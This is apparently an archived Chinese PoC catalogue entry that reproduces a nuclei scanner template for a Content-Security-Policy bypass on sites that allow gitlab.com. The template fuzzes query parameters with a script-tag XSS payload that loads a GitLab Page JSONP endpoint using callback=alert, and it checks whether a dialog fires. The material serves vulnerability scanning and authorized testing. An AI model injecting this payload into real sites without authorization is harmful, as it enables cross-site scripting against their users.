---
title: 'gitlab-page-csp-bypass: Content-Security-Policy Bypass - GitLab Page'
cve: ''
severity: 中危
type: ''
vendor: gitlab
product: gitlab page csp bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/gitlab-page-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/LXONuxcuh64FyxfaXtMGl9_g_wcKEjSJJud8PLpaR9sWrz_AdetSQ2T6YkJlzf7nILNDs4AOZzcduFMFoocR0VSwmK4sPnFyK9b2KY_9UzRiZvkYrJ42Zg
references:
- https://gitlab.com/gitlab-org/gitlab/-/issues/515566
- https://gitlab.com/gitlab-org/gitlab/-/issues/524635
- https://hackerone.com/reports/1588732
- https://gitlab.com/gitlab-org/gitlab/-/issues/364164
- https://gitlab.com/gitlab-org/gitlab/-/issues/374976
- https://gitlab.com/gitlab-org/gitlab/-/issues/353370
- https://gitlab.com/gitlab-org/gitlab/-/issues/409346
- https://docs.gitlab.com/omnibus/settings/configuration.html#set-a-content-security-policy
- https://forum.gitlab.com/t/content-security-policy/92161
- https://gitlab.com/groups/gitlab-org/-/epics/6363
---

# gitlab-page-csp-bypass: Content-Security-Policy Bypass - GitLab Page

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LXONuxcuh64FyxfaXtMGl9_g_wcKEjSJJud8PLpaR9sWrz_AdetSQ2T6YkJlzf7nILNDs4AOZzcduFMFoocR0VSwmK4sPnFyK9b2KY_9UzRiZvkYrJ42Zg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：gitlab page csp bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: gitlab-page-csp-bypass

info:
  name: Content-Security-Policy Bypass - GitLab Page
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,gitlab-page,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "gitlab.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: gitlab_page_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://page.gitlab.com/index.php/form/getForm?munchkinId=194-VVC-221&form=1077&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "gitlab_page_csp_xss == true"
# digest: 490a0046304402200acc53b34f1d448f4b8b51bebbbb41d5b80088741bd9d5d0ec173e1e2671bf65022000f0847a68840900a65fdf3eee2f05290fb724ee7bcfdcd8580af4c8706ec420:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gitlab-page-csp-bypass-content-security-policy-bypass-gitlab-page.yaml`](../../pocs/2025/2025_gitlab-page-csp-bypass-content-security-policy-bypass-gitlab-page.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/gitlab-page-csp-bypass.yaml
- https://gitlab.com/gitlab-org/gitlab/-/issues/515566
- https://gitlab.com/gitlab-org/gitlab/-/issues/524635
- https://hackerone.com/reports/1588732
- https://gitlab.com/gitlab-org/gitlab/-/issues/364164
- https://gitlab.com/gitlab-org/gitlab/-/issues/374976
- https://gitlab.com/gitlab-org/gitlab/-/issues/353370
- https://gitlab.com/gitlab-org/gitlab/-/issues/409346
- https://docs.gitlab.com/omnibus/settings/configuration.html#set-a-content-security-policy
- https://forum.gitlab.com/t/content-security-policy/92161
- https://gitlab.com/groups/gitlab-org/-/epics/6363
